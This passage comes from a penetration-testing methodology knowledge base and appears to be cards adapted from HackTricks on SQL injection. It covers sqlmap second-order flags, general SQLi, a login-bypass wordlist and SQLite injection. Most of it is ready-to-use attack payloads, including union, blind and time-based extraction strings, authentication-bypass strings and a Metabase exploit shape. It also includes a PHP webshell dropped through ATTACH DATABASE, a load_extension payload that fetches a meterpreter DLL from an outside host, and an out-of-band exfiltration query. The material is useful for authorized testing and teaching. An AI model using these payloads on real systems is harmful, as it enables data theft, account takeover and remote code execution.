- --string / --not-string / --regexp / --code / --text-only to stabilize diffing when sink response contains banners, ads, timestamps, or UGC junk
- --minify not here (that is viewstate) - noise reduction via --technique restriction when UNION already known


## Payloads
```
' UNION SELECT 1,2,3-- -
' UNION SELECT 1,2,3,4,5-- -
' UNION SELECT version(),user(),3,4,5-- -
sqlmap -r login.txt -p username --second-url "http://10.10.10.10/details.php"
sqlmap -r login.txt -p username --second-req details.txt
sqlmap -r create.req -p stored_parameter --technique U
sqlmap --tamper tamper.py -r login.txt -p email --second-req second.txt --prefix "a2344r3F'" --technique=U --dbms mysql --union-char "DTEC" -a
```


## Tools
- sqlmap
- custom tamper scripts (Python)
- Burp/local proxy via --proxy


## Notes
- --second-req does NOT replay the payload into a * placeholder in the second request; if the trigger needs the injected value use tamper/--preprocess/local proxy
- Do not rely on --eval for the second request; official --eval is for the primary request flow only
- A negative basic heuristic is not decisive for second-order since the first response only stores
- tamper function must return a payload (return it unchanged when only side-effect requests matter)


## Related
- sqlmap usage
- SQL injection

---

<!-- card:sql-injection.md -->
### ▸ SQL Injection
*source: `methodology/cards/vuln/sql-injection.md`*

# SQL Injection

`pentesting-web/sql-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/README.md)

> Untrusted input alters DB query structure, letting an attacker read/modify/delete data, bypass auth, exfiltrate the database, and in some stacks reach RCE.

## Fire when you see (fingerprints)
- GET/POST params reaching DB queries: id=, user=, search=, category=, sort=, order=, fieldname=, table=
- Server errors or content differences on injecting ' " ` ) etc.
- Same result for ?id=1 and ?id=2-1 (arithmetic) or ?username=x and x' or '1'='1 (logical)
- sort= / order= / column= parameters built into ORDER BY (identifier context, PDO can't bind)
- Field/table name params concatenated into SELECT list (prepared stmts don't protect identifiers)
- APIs accepting structured filter ASTs / JSON predicates (JSON_VALUE, metadata filters)
- PHP+MySQL stacks (PDO emulated prepares default on)
- Login forms using md5($pass,true) raw-hash comparison
- Metabase (POST /api/session/reset_password), Joomla JCTables getrow, Control Web Panel


## Detection
- Escape-context probes: '  "  `  ')  ")  `)  '))  "))  `))  then fix query or append comment
- Comment styles: MySQL #, -- (space after), /**/, /*! */ ; PG/MSSQL/SQLite --, /**/ ; Oracle -- ; HQL none
- Logical confirm: ' or '1'='1 vs and 1=2 ; math confirm: 2-1 == 1
- Timing confirm when no visible change: MySQL sleep(10), PG pg_sleep(10), MSSQL WAITFOR DELAY '0:0:10', Oracle DBMS_PIPE.RECEIVE_MESSAGE, SQLite RANDOMBLOB
- Back-end fingerprint via DBMS-unique tautology functions (conv()=MySQL, @@CONNECTIONS=MSSQL, ROWNUM=Oracle, 5::int=PostgreSQL, sqlite_version()=SQLite)
- For empty-table time-based: use constant derived table SLEEP so delay is row-independent: zzz' OR (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0)) x)-- -
- PDO emulated-prepare smuggling detection: send ?%00, ?%23%00, ?, \%27? keeping other bound params; HY093 'Invalid parameter number' error is the signal
- Use Auto_Wordlists sqli.txt / True-SQLi wordlist for automated confirmation


## Exploitation
- UNION-based: find column count via ORDER BY/GROUP BY N until false, or UNION SELECT null,null...; then UNION SELECT to dump
- Schema dump via information_schema.schemata/tables/columns with group_concat
- Hidden union (blind to union): discern backend query via blind, close it, append UNION
- Error-based: extractvalue/floor(rand) concat to leak data in error messages
- Blind boolean: AND SUBSTR(...,1,1)='A' char-by-char
- Error-blind: AND (SELECT IF(1,(SELECT table_name FROM information_schema.tables),'a')) to force error on correct guess
- Time-based blind: 1 and (select sleep(10) ... where SUBSTR=...)
- Stacked queries (MySQL/MSSQL/PG, not Oracle): QUERY1; QUERY2 — blind only, for DNS/error/delay
- OOB exfil: select load_file(concat('\\\\',version(),'.hacker.site\\a.txt')) ; Oracle XXE via EXTRACTVALUE+xmltype SYSTEM entity
- Routed SQLi: inject query whose output feeds the output-returning query (hex-encode inner payload)
- INSERT abuse: create AdMIn/admin= decoy, ON DUPLICATE KEY UPDATE to reset admin password, multi-row insert to exfil (email=TEST'),('u','p',(select flag...))
- Identifier/subquery injection: SELECT (SELECT token FROM ...) FROM t — works despite bound WHERE param
- Column-name restriction bypass: SELECT F.3 FROM (SELECT 1,2,3 UNION SELECT * FROM flag)F ; or 0 UNION SELECT * FROM flag


## Escalation
- Auth bypass via login-bypass list (sql-login-bypass.md)
- Raw-hash bypass: password ffifdyop → md5(...,true) yields 'or'6... SQL fragment
- Injected-hash bypass: admin' AND 1=0 UNION ALL SELECT 'admin','<md5 of known pass>'
- SQL Truncation: register 'admin[spaces]a' to overwrite real admin (legacy MySQL)
- Structured-builder RCE/admin: Metabase CVE-2026-72898 {"user-id":{"raw":"<SQL>"}} → DB write → admin session → connected-datasource access with app service-account privileges
- When sink is app's own DB: target user IDs, password hashes/reset tokens, is_superuser flags, sessions, API keys
- Chain to RCE per DBMS pages (MySQL LOAD_FILE/INTO OUTFILE, MSSQL xp_cmdshell, PG etc.)


## Bypasses
- No spaces: %09 %0A %0B %0C %0D %A0, /**/ comments, or (1)and(1)=(1)
- No commas: LIMIT 1 OFFSET 0, SUBSTR('SQL' FROM 1 FOR 1), JOIN-based UNION
- Keyword case / equivalents: AND→&&→%26%26, OR→||→%7C%7C, =→LIKE/REGEXP/RLIKE, WHERE→HAVING
- Scientific notation: -1' or 1.e(1) or '1'='1 (AWS WAF MySQL bug)
- JSON-based SQL to evade WAF: ' OR JSON_EXTRACT('{..}','$.name')='..'-- (MySQL), jsonb <@ (PG), -> (SQLite); sqlmap has per-DBMS JSON tamper
- GBK/multibyte: %bf%27 / %A8%27 to defeat addslashes escaping
- Polyglot: SLEEP(1) /*' or SLEEP(1) or '" or SLEEP(1) or "*/
- Routed-SQLi hex encoding to smuggle inner query
- PDO emulated-prepare placeholder smuggling (col=\?%23%00 + crafted name)
- Quoted-input short-circuit in custom escape helpers (JCTables ladb_escape already-quoted branch): '' OR (1=1) OR ''


## Payloads
```
' or 1=1 -- -   /   1' ORDER BY N--+
-1' UniOn Select 1,2,group_concat(0x7c,table_name,0x7c) from information_schema.tables where table_schema=database()
(select 1 and row(1,1)>(select count(*),concat(@@VERSION,0x3a,floor(rand()*2))x from (select 1 union select 2)a group by x limit 1))
zzz' OR (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0)) x)-- -
INSERT ... ON DUPLICATE KEY UPDATE password='<hash>' -- 
'' OR (LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE 0x25757365727325 ORDER BY LENGTH(table_name) LIMIT 1))=10) OR ''
{"token":"...","user-id":{"raw":"<SQL>"},"password":"..."} (Metabase)
?col=\?%23%00&name=x` FROM (SELECT table_name AS `'x` from information_schema.tables)y;%23 (PDO)
' OR JSON_EXTRACT('{"id":14,"name":"Aztalan"}','$.name')='Aztalan'-- -
password=ffifdyop (raw-md5 bypass)
```


## Tools
- sqlmap (sqlmap.md cheatsheet)
- Atlas (WAF-bypass payload suggester)
- PayloadsAllTheThings SQL Injection
- PortSwigger SQLi cheat sheet
- Auto_Wordlists sqli.txt
- sqlwiki.netspi.com


## Notes
- Prepared statements protect VALUES only, never identifiers — ORDER BY/column/table name concatenation stays injectable even with bound params
- Structured query-builder injection (HoneySQL :raw) is an AST-node attack, not a quote-escape — test data-to-syntax boundary: swap scalars for objects/arrays, add undocumented keys, compare across JSON/form encodings
- Metabase compromise triage: POST /api/session/reset_password 400 then GET /api/user/current 200, object-valued user-id, new superuser/API keys
- SQL Truncation largely dead on modern MySQL (insert longer-than-field now errors)


## Related
- sql-injection/sqlmap.md
- login-bypass/sql-login-bypass.md
- sql-injection/mysql-injection/*, mssql-injection.md, oracle-injection.md, postgresql-injection/*, sqlite-injection.md, hql-jpql-injection.md, cypher-injection-neo4j.md
- network-services-pentesting/pentesting-web/salesforce.md (SOQL)
- network-services-pentesting/pentesting-web/supabase-postgrest.md
- ssrf-server-side-request-forgery (OOB DNS via load_file)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Comment-less data extraction via decimal/hex encoding (raw 'Using decimal or hexadecimal' section): the technique of exfiltrating data while creating only ONE account and WITHOUT needing a comment, by concatenating into a VALUES/field position using conv(hex(substr(...)),16,10) or hex(replace(...)) chains. The card's INSERT-abuse bullet only mentions the multi-row '),(...) exfil variant; the single-account arithmetic-concat + decode (binascii.unhexlify) primitive is absent. Add it as its own INSERT/extraction bullet.
- MySQL INSERT time-based detection (name=','');WAITFOR%20DELAY...): the raw page's trick of appending extra ','','' to break out of a VALUES() statement and confirm blind SQLi in an INSERT context. Card covers time-based blind generally but never the INSERT-statement breakout shape. Minor — add to Detection/INSERT-abuse.

---

<!-- card:sql-login-bypass.md -->
### ▸ SQL/XPath/LDAP Login Bypass Payload Wordlist
*source: `methodology/cards/vuln/sql-login-bypass.md`*

# SQL/XPath/LDAP Login Bypass Payload Wordlist

`pentesting-web/login-bypass/sql-login-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/login-bypass/sql-login-bypass.md)

> A mixed authentication-bypass wordlist of SQL, XPath and LDAP injection payloads plus common credentials for defeating login WHERE-clause checks and targeting specific accounts.

## Fire when you see (fingerprints)
- A login/authentication form building a WHERE username=.. AND password=.. query
- Backend DB/directory language varies (MySQL # comments, -- requires trailing whitespace; XPath; LDAP)
- Successful redirect / changed response after injecting OR-true payload


## Detection
- Inject OR-true family and comment-terminators into username/password fields and watch for authenticated session
- Target a named account: submit username administrator'-- - with any password to comment out the password comparison
- Verify which identity the resulting session actually holds (OR 1=1 may return multiple rows; without ORDER BY the first row is non-deterministic) rather than trusting a redirect


## Exploitation
- SQL WHERE-clause comment-out: administrator'-- - preserves username comparison, removes password condition
- OR-true tautologies in many quoting/parenthesis variants (' or '1'='1, ') or ('1'='1, " or "1"="1, oR/comment/encoded forms)
- UNION-based injected credentials: 1234 ' AND 1=0 UNION ALL SELECT 'admin','<md5/sha1 hash>' to supply a known-password row
- XPath bypass expressions: 'or string-length(name(.))<10 or', 'or contains(name,'adm') or', 'or position()=2 or'
- LDAP bypass expressions: *)(&, *)(|(&, admin)(!(&(|, pwd))
- Multibyte/encoded prefixes (%A8%27, %8C%A8%27, %bf') to break out of GBK-style escaping before Or 1=1


## Escalation
- Login bypass -> authenticated/admin session -> account takeover of targeted identity
- Injected-hash row -> control the password value compared when app uses a returned-hash check


## Bypasses
- MySQL comment nuances: # as line comment; -- only a comment when followed by whitespace/control char, hence the -- - form
- Case/whitespace obfuscation: oR, /**/ as space, LimIT, LiKE, || concatenation operator variants
- Multibyte injection prefixes to bypass charset-based quote escaping (%A8%27, %8C%A8%27, %bf')


## Payloads
```
administrator'-- -
' or '1'='1
' or 1=1-- -
') or ('1'='1
" or "1"="1
'oR/**/true-- 2
' AND 1=0 UNION ALL SELECT '', '81dc9bdb52d04dc20036dbd8313ed055' (md5 of 'admin')
ffifdyop
'or string-length(name(.))<10 or'  (XPath)
*)(&  and  admin)(!(&(|  (LDAP)
%bf' Or 1=1 -- 2
```


## Tools
- PayloadsAllTheThings SQL Injection auth-bypass list


## Notes
- This is a mixed unranked wordlist, not an SQL-only ordered sequence; identify the query language first (SQL vs XPath vs LDAP)
- A SQL-side comment-out only removes the SQL password condition; a separate verifier like PHP password_verify() still runs, so a successful query is not always a login bypass
- OR 1=1 can authenticate the wrong user because row order without ORDER BY is not guaranteed
- Hashes in UNION payloads: 81dc9bdb...=md5('admin'), 7110eda4...=sha1('1234')


## Related
- xpath-injection.md#authentication-bypass
- ldap-injection.md#login-bypass
- sql-injection/index.html#authentication-bypass
- sql-injection/index.html#comments
- sql-injection/index.html#injected-hash-authentication-bypass

---

<!-- card:sqlite-injection.md -->
### ▸ SQLite Injection
*source: `methodology/cards/vuln/sqlite-injection.md`*

# SQLite Injection

`pentesting-web/sql-injection/sqlite-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/sqlite-injection.md)

> SQLite-specific injection exploitation: schema enumeration via sqlite_master, blind extraction with a load_extension error oracle, file write via ATTACH DATABASE webshell, and native code loading via load_extension.

## Fire when you see (fingerprints)
- Back end fingerprinted as SQLite (sqlite_version(), last_insert_rowid(), RANDOMBLOB heavy-query delay)
- Embedded app DB, often a .db/.sqlite file; PHP web apps are prime webshell targets
- No information_schema present (SQLite has none)


## Detection
- Enumerate schema in one query via sqlite_master/sqlite_schema sql column
- Use pragma_table_info() table-valued function (SQLite >=3.16.0) for column names
- Blind boolean conditions over sqlite_master using count/length/hex(substr(...))
- Error oracle: load_extension(1) in the ELSE branch of a CASE throws only when condition is false, exposing true/false when responses look identical


## Exploitation
- UNION-based schema and data dump via sqlite_master / pragma_table_info
- Boolean blind extraction character-by-character with hex() comparison
- File write via ATTACH DATABASE (requires stacked queries) to drop a PHP webshell in the web root
- Native code execution via load_extension(X,Y) loading a shared library into the app process (only if extension loading was enabled)


## Escalation
- ATTACH DATABASE webshell -> RCE in PHP web root (PHP runs bytes after <?php, ignoring the 'SQLite format 3' header)
- load_extension of a malicious shared library -> native code in app process


## Bypasses
- sqlite_master vs sqlite_schema alias works across old and new SQLite versions
- Windows: even though DllMain is not a valid SQLite extension init function (so init reports error), the DLL's process-attach routine may still run when loaded via a UNC path


## Payloads
```
' UNION SELECT sql FROM sqlite_master--
' UNION SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%'--
' UNION SELECT group_concat(name) FROM pragma_table_info('users')--
' AND CASE WHEN (SELECT substr(password,1,1) FROM users LIMIT 1)='a' THEN 1 ELSE load_extension(1) END--
'; ATTACH DATABASE '/var/www/shell.php' AS shell; CREATE TABLE shell.pwn (dataz text); INSERT INTO shell.pwn (dataz) VALUES ('<?php system($_GET["cmd"]); ?>');--
' UNION SELECT load_extension('\\evilhost\evilshare\meterpreter.dll','DllMain')--
```


## Tools
- PayloadsAllTheThings (SQLite Injection payloads)


## Notes
- load_extension and extension loading are disabled by default
- ATTACH DATABASE opens/creates a file at any path the process can write


## Related
- sql-injection
- file upload / webshell

---

